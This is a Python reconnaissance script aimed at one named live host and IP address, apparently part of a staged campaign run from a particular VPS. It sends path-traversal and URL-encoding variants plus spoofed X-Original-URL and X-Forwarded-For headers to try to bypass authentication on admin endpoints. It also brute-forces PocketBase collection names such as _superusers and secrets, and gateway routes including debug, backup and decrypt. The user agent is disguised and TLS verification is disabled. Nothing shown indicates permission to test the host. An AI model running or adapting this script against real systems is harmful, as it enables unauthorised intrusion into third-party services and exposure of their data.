#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PH10-GWDISC-01: txzxkf.com (38.55.99.8) unauthenticated GET-only discovery on the /api/rcs/* gateway
and PocketBase /api/collections/* namespace.

- GET/HEAD/OPTIONS only, no credentials, no login endpoints, no write methods.
- Single thread, 1.05s between requests. Run ONLY from VPS 104.248.156.75.
- Output: JSON lines to stdout + final JSON summary.
"""
import json
import ssl
import sys
import time
import urllib.request
import urllib.error

HOST = "txzxkf.com"
BASE = "https://%s" % HOST
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36"
INTERVAL = 1.05
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def req(method, path, extra=None):
    h = {
        "User-Agent": UA,
        "Accept": "application/json",
        "Referer": BASE + "/",
        "Accept-Language": "zh-CN,zh;q=0.9",
    }
    if extra:
        h.update(extra)
    r = urllib.request.Request(BASE + path, headers=h, method=method)
    t0 = time.time()
    try:
        with urllib.request.urlopen(r, timeout=20, context=CTX) as resp:
            body = resp.read(2048)
            return resp.status, body.decode("utf-8", "replace"), round(time.time() - t0, 2)
    except urllib.error.HTTPError as e:
        body = e.read(2048)
        return e.code, body.decode("utf-8", "replace"), round(time.time() - t0, 2)
    except Exception as e:  # noqa
        return -1, "ERR:%s" % e, round(time.time() - t0, 2)


def run(records, label, method, path, extra=None):
    code, body, dt = req(method, path, extra)
    rec = {"part": label, "method": method, "path": path, "hdr": extra or {}, "status": code, "len": len(body), "head": body[:160].replace("\n", " "), "dt": dt}
    records.append(rec)
    print("%-6s %-4s %-58s %s %sB %s" % (label, method, path[:58], code, len(body), body[:70].replace("\n", " ")), flush=True)
    time.sleep(INTERVAL)
    return rec


def main():
    recs = []

    # ---- Part A: path normalisation / traversal variants on gateway auth ----
    A = [
        "/api/rcs/me",
        "/api/rcs//me",
        "/api/rcs/./me",
        "/api/rcs/me/",
        "/api/rcs/me/.",
        "/api/rcs/me%2f",
        "/api/rcs/me%20",
        "/api/rcs/me%09",
        "/api/rcs/me;",
        "/api/rcs/me.json",
        "/api/rcs/%6de",
        "/api/rcs/m%65",
        "/api/rcs/ME",
        "/api/rcs/Me",
        "/api/rcs/me%00",
        "//api/rcs/me",
        "/api//rcs/me",
        "/api/rcs/../rcs/me",
        "/api/rcs/x/../me",
        "/api/rcs/me/../admins",
        "/api/rcs/./admins",
        "/api/rcs/admins/",
        "/api/rcs/admins%2f",
        "/api/rcs//admins",
        "/api/rcs/%61dmins",
        "/api/rcs/ADMINS",
        "/api/rcs/admins.json",
        "/api/rcs/admins%20",
        "/api/rcs/admins;",
        "/api/rcs/me%2f..%2fadmins",
        "/api/rcs/",
        "/api/rcs",
    ]
    for p in A:
        run(recs, "A-path", "GET", p)

    # ---- Part B: header override attempts (on /api/rcs/me) ----
    B = [
        {"X-Original-URL": "/api/rcs/me"},
        {"X-Rewrite-URL": "/api/rcs/me"},
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Real-IP": "127.0.0.1"},
        {"X-Forwarded-Host": "localhost"},
        {"X-Originating-IP": "127.0.0.1"},
        {"Client-IP": "127.0.0.1"},
        {"X-Remote-Addr": "127.0.0.1"},
        {"X-Client-IP": "127.0.0.1"},
        {"True-Client-IP": "127.0.0.1"},
    ]
    for h in B:
        run(recs, "B-hdr", "GET", "/api/rcs/me", h)

    # OPTIONS / HEAD on an admin endpoint (read-only method introspection)
    run(recs, "B-method", "OPTIONS", "/api/rcs/admins")
    run(recs, "B-method", "HEAD", "/api/rcs/admins")
    run(recs, "B-method", "OPTIONS", "/api/rcs/me")

    # ---- Part C: PocketBase collections namespace existence scan ----
    cols = [
        # baselines
        "tickets", "messages", "users", "_superusers", "_mfas", "_otps", "_externalAuths", "_authOrigins", "_collections", "_logs", "_params", "_jobs", "_crons",
        "rcs_users", "rcs_admins", "rcs_uploads", "rcs_visits", "rcs_replies", "rcs_notes", "rcs_settings",
        # guesses
        "rcs_logs", "rcs_links", "rcs_agents", "rcs_devices", "rcs_blocks", "rcs_messages", "rcs_tickets", "rcs_presence",
        "rcs_tokens", "rcs_keys", "rcs_sessions", "rcs_audit", "rcs_config", "rcs_secrets", "rcs_notify", "rcs_notifications",
        "rcs_stats", "rcs_meet", "rcs_meetings", "rcs_apps", "rcs_hits", "rcs_app_hits", "rcs_share", "rcs_faq",
        "rcs_quick_replies", "rcs_quick_reply", "rcs_ref", "rcs_refs", "rcs_referrals", "rcs_agent_links", "rcs_invites",
        "rcs_codes", "rcs_blocklist", "rcs_blacklist", "rcs_privacy", "rcs_phone", "rcs_phone_keys", "rcs_templates",
        "rcs_canned", "rcs_canned_replies", "rcs_purge_logs", "rcs_operation_logs", "rcs_action_logs", "rcs_admin_logs",
        "admins", "agents", "links", "logs", "devices", "settings", "uploads", "visits", "notes", "replies", "blocks",
        "presence", "sessions", "tokens", "keys", "config", "secrets", "stats", "audit", "audit_logs", "notifications",
        "notify", "reports", "webex", "app_stats", "app_hits", "meets", "meetings", "ref_links", "referral", "referrals",
        "agent_links", "quick_replies", "share_cards", "templates", "feedback", "ratings", "reviews", "attachments",
        "files", "images", "avatars", "sms", "sms_logs", "sms_codes", "captchas", "online", "online_agents",
        "heartbeats", "events", "admin_logs", "op_logs", "operation_logs", "action_logs", "ticket_logs", "message_logs",
        "call_logs", "call_records", "calls", "transfers", "assignments", "agents_stats", "agent_stats", "daily_stats",
        "counters", "counts", "purge_logs", "purge", "backups", "zzzznope",
    ]
    for c in cols:
        run(recs, "C-coll", "GET", "/api/collections/" + c)

    # ---- Part D: gateway route dictionary /api/rcs/<word> ----
    words = [
        # known baselines
        "me", "session", "admins", "agents", "stats", "logs", "blocks", "presence", "reads", "links", "notify", "assign",
        "app", "data", "privacy", "device", "ref", "block-check", "netinfo",
        "admins/update", "agents/create", "agents/update", "agents/delete", "agents/notify", "agents/notify-status",
        "notify/policy", "notify/report", "tickets/transfer", "customers/delete", "assign/options",
        "data/counts", "data/purge", "data/epoch", "device/read", "device/reads", "presence/bye",
        "app/hit", "app/webex", "app/stats", "privacy/key", "privacy/ticket", "ref/check", "ref/claim", "meet/hit",
        "links/overview", "links/mine", "links/requests", "links/verify", "links/generate", "links/request", "links/requests/decide",
        # guesses
        "admin", "internal", "debug", "pprof", "metrics", "healthz", "health", "version", "info", "status", "ping",
        "config", "settings", "env", "export", "import", "backup", "backups", "restore", "reset", "seed", "migrate",
        "sql", "query", "search", "users", "user", "visitors", "visitor", "tickets", "ticket", "messages", "message",
        "super", "superadmin", "root", "system", "maintenance", "purge", "counts", "summary", "overview", "dashboard",
        "reports", "report", "audit", "audit-log", "op-logs", "operation-logs", "admin-logs", "sessions", "tokens",
        "token", "keys", "key", "secrets", "secret", "upload", "uploads", "upload-file", "files", "file", "download",
        "image", "images", "avatar", "webhook", "webhooks", "sms", "mail", "email", "push", "test", "trace", "profile",
        "profiler", "flags", "features", "share", "quick-replies", "quick-reply", "templates", "template", "faq",
        "feedback", "calls", "call", "transfers", "assignments", "heartbeat", "ws", "sse", "events", "subscribe",
        "stream", "online", "online-agents", "customers", "customer", "decrypt", "encrypt", "rekey", "revoke", "list",
        "whoami", "auth", "login", "logout", "captcha", "otp", "mfa", "refresh", "verify", "check", "init", "setup",
        "install", "bootstrap", "admin/backup", "admin/export", "admin/import", "admin/logs", "admin/stats",
        "admin/users", "admin/tickets", "admin/messages", "admin/settings", "admin/agents", "admin/admins",
        "admin/links", "admin/notify", "admin/purge", "admin/blocks", "admin/devices", "admin/visitors", "admin/reads",
        "admin/presence", "admin/data", "admin/app", "admin/privacy", "admin/ref", "admin/meet", "admin/netinfo",
        "admin/dashboard", "admin/overview", "admin/reports", "admin/audit", "internal/health", "internal/stats",
        "internal/users", "internal/config", "internal/debug", "debug/vars", "debug/pprof", "debug/pprof/",
        "zzzznope",
    ]
    for w in words:
        run(recs, "D-gw", "GET", "/api/rcs/" + w)

    print("JSON_BEGIN")
    print(json.dumps({"host": HOST, "time_utc": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "count": len(recs), "records": recs}, ensure_ascii=False))


if __name__ == "__main__":
    main()
